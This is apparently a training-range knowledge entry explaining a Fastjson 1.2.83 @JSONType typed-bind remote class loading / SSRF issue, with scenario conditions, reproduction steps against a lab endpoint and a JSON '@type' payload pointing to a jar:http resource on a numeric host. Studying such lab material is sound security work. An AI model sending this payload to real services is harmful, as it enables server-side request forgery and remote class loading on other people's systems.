---
id: v183-jsontype
title: Fastjson 1.2.83 @JSONType typed-bind Remote Class Loading / SSRF Reproduction
category: FastJSON <=1.2.83 High-version Exploits
navLabel: 1.2.83 JSONType Class Loading
navOrder: 24
learnOrder: 41
difficulty: Beginner
affected: Original scenario
scenario: v183-jsontype
businessEndpoint: /api/jsontype-bound
businessField: prefs
summary: "With reference to dinosn/fastjson-jsontype-rce-lab: in specific typed-bind scenarios on versions 1.2.66~1.2.83, checkAutoType first probes class resources through defaultClassLoader. The LaunchedURLClassLoader in a Spring Boot fat jar environment can handle jar:http resources; on JDK8 it can proceed to remote class loading conditions, while on JDK9+ usually only remote HTTP/JAR probing behavior can be observed. The current range uses JSON.parseObject(body, JsonTypeBoundDto.class) with autoType OFF and returns jsonTypeLabCondition at /api/jsontype-bound to help determine whether the conditions are met."
source: 1.0.0
versions: 1.2.83
---

# Fastjson 1.2.83 @JSONType typed-bind Remote Class Loading / SSRF Reproduction

## Overview
With reference to dinosn/fastjson-jsontype-rce-lab: in specific typed-bind scenarios on versions 1.2.66~1.2.83, checkAutoType first probes class resources through defaultClassLoader. The LaunchedURLClassLoader in a Spring Boot fat jar environment can handle jar:http resources; on JDK8 it can proceed to remote class loading conditions, while on JDK9+ usually only remote HTTP/JAR probing behavior can be observed. The current range uses JSON.parseObject(body, JsonTypeBoundDto.class) with autoType OFF and returns jsonTypeLabCondition at /api/jsontype-bound to help determine whether the conditions are met.

## Scenario information
- Fastjson: 1.2.66~1.2.83
- Recommended environment: JDK8 + Spring Boot LaunchedURLClassLoader
- Entry: typed-bind / autoType OFF
- JDK9+: primarily verifies SSRF/remote resource probing

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/jsontype-bound);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "@type": "jar:http:..2130706433:8000.probe!.POC",
  "x": 1
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "Fastjson 1.2.83 @JSONType typed-bind Remote Class Loading / SSRF Reproduction" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `v183-jsontype`
- Default endpoint: `/api/jsontype-bound`
